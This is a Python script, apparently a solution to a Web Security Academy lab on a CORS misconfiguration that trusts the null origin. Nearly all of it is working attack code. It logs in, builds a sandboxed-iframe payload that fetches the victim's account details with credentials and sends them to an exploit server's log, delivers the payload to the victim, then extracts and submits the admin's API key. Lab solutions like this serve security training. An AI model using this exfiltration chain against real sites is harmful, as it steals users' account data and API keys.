# python cross_origin_resource_sharing_solution_2.py -t https://0a190036040b4341808d9e8c00a200cb.web-security-academy.net/ -u wiener -p peter -es https://exploit-0a3f00510465433180b19d120195004e.exploit-server.net/ --proxy http://127.0.0.1:8080

import httpx
import re
import argparse
import urllib.parse
import time


class CrossOriginResourceSharingExploit:
    def __init__(self, target_url, username, password, exploit_server, proxy=None):
        self.url = target_url.rstrip('/')
        self.username = username
        self.password = password
        self.exploit_server = exploit_server.rstrip('/')

        self.session = httpx.Client(
            http2=True,
            timeout=30,
            verify=False,
            proxy=proxy,
            follow_redirects=False
        )

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")

    def extract_csrf_token(self, html_text):
        match = re.findall(r'(?<=name="csrf"\svalue=")[^"]+', html_text)
        return match[0] if match else None

    def login(self, username, password, follow_redirects=False):
        login_url = f"{self.url}/login"
        res = self.session.get(login_url)
        csrf_token = self.extract_csrf_token(res.text)

        data = {
            "username": username,
            "password": password,
            "csrf": csrf_token
        }

        res = self.session.post(login_url, data=data, follow_redirects=follow_redirects)
        print(f"[*] POST /login → {res.status_code}")
        return res

    def send_request_get(self, url, headers=None, follow_redirects=False):
        response = self.session.get(url=url, headers=headers, follow_redirects=follow_redirects)
        return response

    def send_request_post(self, url, data=None, headers=None, follow_redirects=False):
        response = self.session.post(url=url, data=data, headers=headers, follow_redirects=follow_redirects)
        return response

    def action_payload_exploit_server(self, formAction, payload=None, follow_redirects=False):
        url = self.exploit_server

        data = {
            "urlIsHttps": "on",
            "responseFile": "/exploit",
            "responseHead": "HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=utf-8",
            "responseBody": payload,
            "formAction": formAction,
        }

        respone = self.session.post(url=url, data=data, follow_redirects=follow_redirects)
        return respone

    def get_access_log(self):
        """Lấy Access Log từ Exploit Server"""
        log_url = f"{self.exploit_server}/log"
        res = self.session.get(log_url, follow_redirects=True)
        return res.text

    def check_solved(self, follow_redirects=True):
        res = self.session.get(f"{self.url}/", follow_redirects=follow_redirects)
        return "Congratulations, you solved the lab!" in res.text


def main():
    parser = argparse.ArgumentParser(description="Lab: CORS vulnerability with trusted null origin")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-u", "--username", required=True, help="Valid username (wiener)")
    parser.add_argument("-p", "--password", required=True, help="Valid password (peter)")
    parser.add_argument("-es", "--exploit-server", required=True, help="Exploit server URL (e.g. http://exploit-xxx.exploit-server.net)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()

    exploit_bot = CrossOriginResourceSharingExploit(
        args.target,
        args.username,
        args.password,
        args.exploit_server,
        args.proxy
    )

    # STEP 1: Login
    print("\n[*] STEP 1: Login")
    res = exploit_bot.login(exploit_bot.username, exploit_bot.password)
    if res.status_code != 302:
        print(f"[-] Login failed: {res.status_code}")
        return

    # STEP 2: Kiểm tra lỗ hổng CORS (null origin)
    print("\n[*] STEP 2: Kiểm tra lỗ hổng CORS (null origin)")
    
    # Gửi request với Origin: null để kiểm tra phản chiếu
    res_test = exploit_bot.send_request_get(
        f"{exploit_bot.url}/accountDetails",
        headers={"Origin": "null"},
        follow_redirects=False
    )
    
    acao = res_test.headers.get("Access-Control-Allow-Origin")
    acac = res_test.headers.get("Access-Control-Allow-Credentials")
    
    print(f"[*] Access-Control-Allow-Origin: {acao}")
    print(f"[*] Access-Control-Allow-Credentials: {acac}")
    
    if acao != "null" or acac != "true":
        print("[-] Server không phản chiếu Origin: null hoặc không cho phép credentials.")
        print("[-] Lỗ hổng có thể không tồn tại.")
        return
    
    print("[+] Lỗ hổng CORS tồn tại: Server whitelist origin null và cho phép credentials!")

    # STEP 3: Tạo payload độc hại
    print("\n[*] STEP 3: Tạo payload khai thác (iframe sandbox + fetch)")
    
    # Payload sử dụng iframe sandbox để tạo Origin: null
    # Sử dụng <img onerror> thay vì <script> để tránh filter (nếu có)
    payload = f'''
    <iframe sandbox="allow-scripts allow-top-navigation allow-forms" 
            srcdoc="<img src=x onerror=&quot;fetch('{exploit_bot.url}/accountDetails',{{credentials:'include'}}).then(r=>r.text()).then(d=>location='{exploit_bot.exploit_server}/log?key='+encodeURIComponent(d))&quot;>">
    </iframe>
    '''
    
    print(f"[+] Payload:\n{payload}")
    
    # Lưu payload lên Exploit Server
    exploit_bot.action_payload_exploit_server(payload=payload, formAction="STORE", follow_redirects=True)
    print("[+] Payload stored successfully.")

    # STEP 4: Gửi payload đến victim
    print("\n[*] STEP 4: Gửi payload đến victim (admin)")
    exploit_bot.action_payload_exploit_server(payload=payload, formAction="DELIVER_TO_VICTIM", follow_redirects=True)
    print("[+] Payload delivered to victim.")

    # STEP 5: Chờ victim truy cập và lấy log
    print("\n[*] STEP 5: Chờ victim truy cập và lấy Access Log...")
    time.sleep(3)  # Đợi victim truy cập
    
    log_text = exploit_bot.get_access_log()
    print(f"[+] Access Log (500 ký tự đầu):\n{log_text[:500]}...")
    
    # Trích xuất API key từ log (URL-encoded)
    # Log có dạng: GET /log?key=%7B...%22apikey%22%3A%20%22...%22...%7D
    apikey_match = re.search(r'apikey%22%3A%20%22([a-zA-Z0-9]+)%22', log_text)
    if not apikey_match:
        # Thử tìm dạng không encode (nếu có)
        apikey_match = re.search(r'"apikey":\s*"([a-zA-Z0-9]+)"', log_text)
    
    if not apikey_match:
        print("[-] Không tìm thấy API key trong log.")
        print("[*] Có thể victim chưa truy cập hoặc payload thất bại.")
        print(f"[*] Hãy kiểm tra thủ công tại: {exploit_bot.exploit_server}/log")
        return
    
    apikey = apikey_match.group(1)
    print(f"[+] API key của admin: {apikey}")

    # STEP 6: Submit API key
    print("\n[*] STEP 6: Submit API key để hoàn thành lab")
    submit_url = f"{exploit_bot.url}/submitSolution"
    data = {"answer": apikey}
    res_submit = exploit_bot.send_request_post(submit_url, data=data, follow_redirects=True)
    
    print(f"[+] Submit response: {res_submit.status_code}")
    if '"correct":true' in res_submit.text:
        print("[+] Solved lab!")
    else:
        print("[-] Failed to solve lab.")
        print(f"[DEBUG] Response: {res_submit.text}")


if __name__ == "__main__":
    main()